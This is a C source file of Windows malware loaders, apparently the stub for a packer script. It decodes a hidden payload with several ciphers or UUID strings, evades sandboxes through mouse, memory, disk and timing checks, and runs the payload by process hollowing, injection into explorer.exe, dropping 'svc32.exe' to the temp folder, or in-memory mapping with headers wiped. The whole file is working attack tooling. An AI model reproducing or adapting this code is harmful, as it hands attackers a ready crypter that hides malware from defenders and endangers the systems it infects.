/* Loaders for packers.py. SOURCE says where the payload is, CODING how it is hidden, START how it runs,
   HOST which part of the file does all this. */
#include <windows.h>
#include <winternl.h>
#include <tlhelp32.h>
#include <wincrypt.h>
#include <bcrypt.h>
#include <intrin.h>
#include <rpc.h>
#include "payload.h"

enum { FROM_DATA, FROM_RESOURCE, FROM_OVERLAY };
enum { XORSHIFT, CRYPTOAPI_RC4, LZNT1, BCRYPT_AES, UUIDS, THREADS };
enum { IN_PROCESS, HOLLOWED, DROPPED, INJECTED, IN_THREAD, NO_SIGNATURES, NO_HEADERS };
enum { PROGRAM, TLS_CALLBACK, LIBRARY, EXPORT };

#define HEADERS(image) ((IMAGE_NT_HEADERS *)((BYTE *)(image) + ((IMAGE_DOS_HEADER *)(image))->e_lfanew))
#define FUNCTION(module, name, type) ((type)GetProcAddress(GetModuleHandleA(module), name))

/* Whether this looks like a sandbox: a small or empty machine, a still mouse, or time that does not add up. */
static BOOL watched(void)
{
    MEMORYSTATUSEX memory = {sizeof memory};
    ULARGE_INTEGER disk = {0};
    POINT before, after;
    WIN32_FIND_DATAA item;
    HANDLE search = FindFirstFileA("C:\\Windows\\*", &item);
    DWORD ticks = GetTickCount(), files = 0;
    volatile DWORD waste;
    ULONGLONG cycles;
    int info[4];

    for (waste = 0; waste < 5000000; waste++)
        ;
    while (search != INVALID_HANDLE_VALUE && FindNextFileA(search, &item))
        files++;
    GlobalMemoryStatusEx(&memory);
    GetDiskFreeSpaceExA("C:\\", 0, &disk, 0);
    GetCursorPos(&before);
    Sleep(5000);
    GetCursorPos(&after);
    ticks = GetTickCount() - ticks;
    cycles = __rdtsc();
    __cpuid(info, 1);
    cycles = __rdtsc() - cycles;
    return memory.ullTotalPhys >> 32 == 0 || disk.QuadPart >> 36 == 0 || files < 5 || ticks < 5000 || cycles > 1000 ||
           before.x == after.x && before.y == after.y;
}

static BYTE *allocate(DWORD size, DWORD protection)
{
    return VirtualAlloc(0, size, MEM_COMMIT | MEM_RESERVE, protection);
}

static BYTE *fetch(DWORD *size)
{
    BYTE *copy;

    if (SOURCE == FROM_DATA) {
        *size = sizeof payload;
        copy = allocate(*size, PAGE_READWRITE);
        memcpy(copy, payload, *size);
    } else if (SOURCE == FROM_RESOURCE) {
        HRSRC item = FindResourceA(0, "DATA1", "STUFF");

        *size = SizeofResource(0, item);
        copy = HeapAlloc(GetProcessHeap(), 0, *size);
        memcpy(copy, LockResource(LoadResource(0, item)), *size);
    } else {
        char path[MAX_PATH];
        HANDLE file;
        DWORD total, got;

        GetModuleFileNameA(0, path, MAX_PATH);
        file = CreateFileA(path, GENERIC_READ, FILE_SHARE_READ, 0, OPEN_EXISTING, 0, 0);
        total = GetFileSize(file, 0);
        copy = allocate(total, PAGE_READWRITE);
        ReadFile(file, copy, total, &got, 0);
        CloseHandle(file);
        *size = *(DWORD *)(copy + total - 4);
        copy += total - 4 - *size;
    }
    return copy;
}

/* Two threads decode alternate blocks. Each keeps the whole key stream in a thread-local variable of its own,
   waits for its turn, and reports to a completion port. */
#ifdef _WIN64
#define THREAD_BLOCKS ((BYTE **)__readgsqword(0x58))
#else
#define THREAD_BLOCKS ((BYTE **)__readfsdword(0x2C))
#endif
extern ULONG _tls_index;
extern char _tls_start;
static DWORD stream __attribute__((section(".tls$BBB"), used)) = 0x1234567;
static struct {
    BYTE *data;
    DWORD size, slot;
    HANDLE turns[2], port, begin;
} shared;

static DWORD WINAPI decode_blocks(void *number)
{
    DWORD *state = (DWORD *)(THREAD_BLOCKS[_tls_index] + ((char *)&stream - &_tls_start)), i;

    TlsSetValue(shared.slot, number);
    WaitForSingleObject(shared.begin, INFINITE);
    for (i = 0; i < shared.size; i++) {
        DWORD mine = (DWORD)(ULONG_PTR)TlsGetValue(shared.slot);

        if (i % 1024 == 0 && i / 1024 % 2 == mine)
            WaitForSingleObject(shared.turns[mine], INFINITE);
        *state ^= *state << 13;
        *state ^= *state >> 17;
        *state ^= *state << 5;
        if (i / 1024 % 2 == mine)
            shared.data[i] ^= (BYTE)*state;
        if (i % 1024 == 1023 && i / 1024 % 2 == mine)
            ReleaseSemaphore(shared.turns[!mine], 1, 0);
    }
    PostQueuedCompletionStatus(shared.port, 0, 7, 0);
    return 0;
}

static void decode_in_threads(BYTE *data, DWORD size)
{
    ULONGLONG *clock = (ULONGLONG *)0x7FFE0008, before = *clock;
    DWORD i, got;
    ULONG_PTR key;
    OVERLAPPED *item;

    Sleep(50);
    if (*clock - before < 30 * 10000)
        ExitProcess(6);
    shared.data = data;
    shared.size = size;
    shared.slot = TlsAlloc();
    shared.port = CreateIoCompletionPort(INVALID_HANDLE_VALUE, 0, 0, 0);
    shared.begin = CreateEventA(0, TRUE, FALSE, 0);
    for (i = 0; i < 2; i++)
        shared.turns[i] = CreateSemaphoreA(0, !i, 1, 0);
    for (i = 0; i < 2; i++)
        CreateThread(0, 0, decode_blocks, (void *)(ULONG_PTR)i, 0, 0);
    if (GetQueuedCompletionStatus(shared.port, &got, &key, &item, 100))
        ExitProcess(10);
    SetEvent(shared.begin);
    for (i = 0; i < 2; i++)
        if (!GetQueuedCompletionStatus(shared.port, &got, &key, &item, INFINITE) || key != 7)
            ExitProcess(11);
}

static BYTE *decode(BYTE *data, DWORD *size)
{
    if (CODING == XORSHIFT) {
        DWORD state = 0x1234567, i;

        for (i = 0; i < *size; i++) {
            state ^= state << 13;
            state ^= state >> 17;
            state ^= state << 5;
            data[i] ^= (BYTE)state;
        }
    } else if (CODING == THREADS) {
        decode_in_threads(data, *size);
    } else if (CODING == CRYPTOAPI_RC4) {
        HCRYPTPROV provider;
        HCRYPTHASH hash;
        HCRYPTKEY key;

        CryptAcquireContextA(&provider, 0, 0, PROV_RSA_AES, CRYPT_VERIFYCONTEXT);
        CryptCreateHash(provider, CALG_MD5, 0, 0, &hash);
        CryptHashData(hash, (BYTE *)"hunter2", 7, 0);
        CryptDeriveKey(provider, CALG_RC4, hash, 0, &key);
        CryptDecrypt(key, 0, TRUE, 0, data, size);
    } else if (CODING == LZNT1) {
        typedef LONG(WINAPI *Decompress)(USHORT, BYTE *, ULONG, BYTE *, ULONG, ULONG *);
        ULONG got = 0, room = 8 << 20;
        BYTE *out = allocate(room, PAGE_READWRITE);

        if (FUNCTION("ntdll.dll", "RtlDecompressBuffer", Decompress)(2, out, room, data, *size, &got))
            ExitProcess(7);
        *size = got;
        data = out;
    } else if (CODING == UUIDS) {
        DWORD count = *size / 37, i;
        BYTE *out = allocate(count * 16, PAGE_READWRITE);

        for (i = 0; i < count; i++)
            UuidFromStringA(data + i * 37, (UUID *)(out + i * 16));
        *size = count * 16;
        data = out;
    } else {
        BCRYPT_ALG_HANDLE algorithm;
        BCRYPT_KEY_HANDLE key;
        BYTE secret[16] = "0123456789abcde", vector[16] = "abcdefghijklmno";
        ULONG got;

        BCryptOpenAlgorithmProvider(&algorithm, L"AES", 0, 0);
        BCryptSetProperty(algorithm, L"ChainingMode", (BYTE *)L"ChainingModeCBC", sizeof L"ChainingModeCBC", 0);
        BCryptGenerateSymmetricKey(algorithm, &key, 0, 0, secret, 16, 0);
        if (BCryptDecrypt(key, data, *size, 0, vector, 16, data, *size, &got, 1))
            ExitProcess(8);
        *size = got;
    }
    return data;
}

static void relocate(BYTE *image)
{
    IMAGE_DATA_DIRECTORY table = HEADERS(image)->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC];
    ULONG_PTR delta = (ULONG_PTR)image - HEADERS(image)->OptionalHeader.ImageBase;
    BYTE *position = image + table.VirtualAddress, *end = position + table.Size;

    while (delta && position < end) {
        IMAGE_BASE_RELOCATION *block = (IMAGE_BASE_RELOCATION *)position;
        WORD *entries = (WORD *)(block + 1);
        DWORD i;

        if (!block->SizeOfBlock)
            break;
        for (i = 0; i < (block->SizeOfBlock - sizeof *block) / 2; i++)
            if (entries[i] >> 12)
                *(ULONG_PTR *)(image + block->VirtualAddress + (entries[i] & 4095)) += delta;
        position += block->SizeOfBlock;
    }
}

static void link_imports(BYTE *image)
{
    IMAGE_DATA_DIRECTORY table = HEADERS(image)->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT];
    IMAGE_IMPORT_DESCRIPTOR *item = (IMAGE_IMPORT_DESCRIPTOR *)(image + table.VirtualAddress);

    for (; table.Size && item->Name; item++) {
        HMODULE module = LoadLibraryA((char *)image + item->Name);
        ULONG_PTR *names = (ULONG_PTR *)(image + (item->OriginalFirstThunk ? item->OriginalFirstThunk : item->FirstThunk));
        ULONG_PTR *slots = (ULONG_PTR *)(image + item->FirstThunk);

        for (; *names; names++, slots++)
            *slots = (ULONG_PTR)GetProcAddress(module, IMAGE_SNAP_BY_ORDINAL(*names) ? (char *)IMAGE_ORDINAL(*names)
                                                                                      : (char *)image + *names + 2);
    }
}

static void run_here(BYTE *file, DWORD size)
{
    IMAGE_NT_HEADERS *headers = HEADERS(file);
    IMAGE_SECTION_HEADER *section = IMAGE_FIRST_SECTION(headers);
    BYTE *image = allocate(headers->OptionalHeader.SizeOfImage, PAGE_EXECUTE_READWRITE);
    void *entry = image + headers->OptionalHeader.AddressOfEntryPoint;
    int i;

    memcpy(image, file, headers->OptionalHeader.SizeOfHeaders);
    for (i = 0; i < headers->FileHeader.NumberOfSections; i++, section++)
        memcpy(image + section->VirtualAddress, file + section->PointerToRawData, section->SizeOfRawData);
    relocate(image);
    link_imports(image);
    if (START == NO_SIGNATURES) {
        HEADERS(image)->Signature = 0;
        *(WORD *)image = 0;
        SecureZeroMemory(file, size);
    } else if (START == NO_HEADERS) {
        SecureZeroMemory(image, 0x1000);
        SecureZeroMemory(file, size);
    }
    if (START == IN_THREAD)
        WaitForSingleObject(CreateThread(0, 0, entry, 0, 0, 0), INFINITE);
    else
        ((void (*)(void))entry)();
}

static void run_hollowed(BYTE *file)
{
    typedef LONG(WINAPI *Unmap)(HANDLE, void *);
    IMAGE_NT_HEADERS *headers = HEADERS(file);
    IMAGE_SECTION_HEADER *section = IMAGE_FIRST_SECTION(headers);
    BYTE *base = (BYTE *)headers->OptionalHeader.ImageBase, *image;
    CONTEXT *context = (CONTEXT *)allocate(4096, PAGE_READWRITE);
    STARTUPINFOA startup = {sizeof startup};
    PROCESS_INFORMATION process;
    char path[MAX_PATH];
    int i;

    GetModuleFileNameA(0, path, MAX_PATH);
    if (!CreateProcessA(path, 0, 0, 0, 0, CREATE_SUSPENDED, 0, 0, &startup, &process))
        ExitProcess(3);
    context->ContextFlags = CONTEXT_FULL;
    GetThreadContext(process.hThread, context);
    FUNCTION("ntdll.dll", "NtUnmapViewOfSection", Unmap)(process.hProcess, base);
    image = VirtualAllocEx(process.hProcess, base, headers->OptionalHeader.SizeOfImage, MEM_COMMIT | MEM_RESERVE,
                           PAGE_EXECUTE_READWRITE);
    if (!image)
        ExitProcess(4);
    WriteProcessMemory(process.hProcess, image, file, headers->OptionalHeader.SizeOfHeaders, 0);
    for (i = 0; i < headers->FileHeader.NumberOfSections; i++, section++)
        WriteProcessMemory(process.hProcess, image + section->VirtualAddress, file + section->PointerToRawData,
                           section->SizeOfRawData, 0);
#ifdef _WIN64
    WriteProcessMemory(process.hProcess, (void *)(context->Rdx + 16), &image, 8, 0);
    context->Rcx = (ULONG_PTR)image + headers->OptionalHeader.AddressOfEntryPoint;
#else
    WriteProcessMemory(process.hProcess, (void *)(context->Ebx + 8), &image, 4, 0);
    context->Eax = (ULONG_PTR)image + headers->OptionalHeader.AddressOfEntryPoint;
#endif
    SetThreadContext(process.hThread, context);
    ResumeThread(process.hThread);
}

static void run_dropped(BYTE *file, DWORD size)
{
    STARTUPINFOA startup = {sizeof startup};
    PROCESS_INFORMATION process;
    char path[MAX_PATH];
    HANDLE target;
    DWORD written;

    GetTempPathA(MAX_PATH, path);
    lstrcatA(path, "svc32.exe");
    target = CreateFileA(path, GENERIC_WRITE, 0, 0, CREATE_ALWAYS, 0, 0);
    WriteFile(target, file, size, &written, 0);
    CloseHandle(target);
    CreateProcessA(path, 0, 0, 0, 0, 0, 0, 0, &startup, &process);
    WaitForSingleObject(process.hProcess, INFINITE);
}

static void run_injected(BYTE *file, DWORD size)
{
    HANDLE list = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0), process;
    PROCESSENTRY32 item = {sizeof item};
    DWORD target = 0;
    BYTE *remote;
    BOOL more;

    for (more = Process32First(list, &item); more; more = Process32Next(list, &item))
        if (!lstrcmpiA(item.szExeFile, "explorer.exe"))
            target = item.th32ProcessID;
    process = OpenProcess(PROCESS_ALL_ACCESS, 0, target);
    if (!process)
        ExitProcess(5);
    remote = VirtualAllocEx(process, 0, size, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    WriteProcessMemory(process, remote, file, size, 0);
    CreateRemoteThread(process, 0, 0, (void *)(remote + 0x400), 0, 0, 0);
}

static void load(void)
{
    DWORD size;
    BYTE *file;

    if (CODING == UUIDS && watched())
        return;
    file = fetch(&size);
    file = decode(file, &size);
    if (*(WORD *)file != IMAGE_DOS_SIGNATURE)
        ExitProcess(9);
    if (START == HOLLOWED)
        run_hollowed(file);
    else if (START == DROPPED)
        run_dropped(file, size);
    else if (START == INJECTED)
        run_injected(file, size);
    else
        run_here(file, size);
}

#if HOST == 1
static void NTAPI before_main(void *module, DWORD reason, void *reserved)
{
    if (reason == DLL_PROCESS_ATTACH)
        load();
}

PIMAGE_TLS_CALLBACK callback __attribute__((section(".CRT$XLD"), used)) = before_main;
#endif

#if HOST == 2
BOOL WINAPI DllMain(HINSTANCE module, DWORD reason, void *reserved)
{
    if (reason == DLL_PROCESS_ATTACH)
        load();
    return TRUE;
}
#elif HOST == 3
__declspec(dllexport) void Start(void)
{
    load();
}
#else
int main(void)
{
    if (HOST == PROGRAM)
        load();
    return 0;
}
#endif
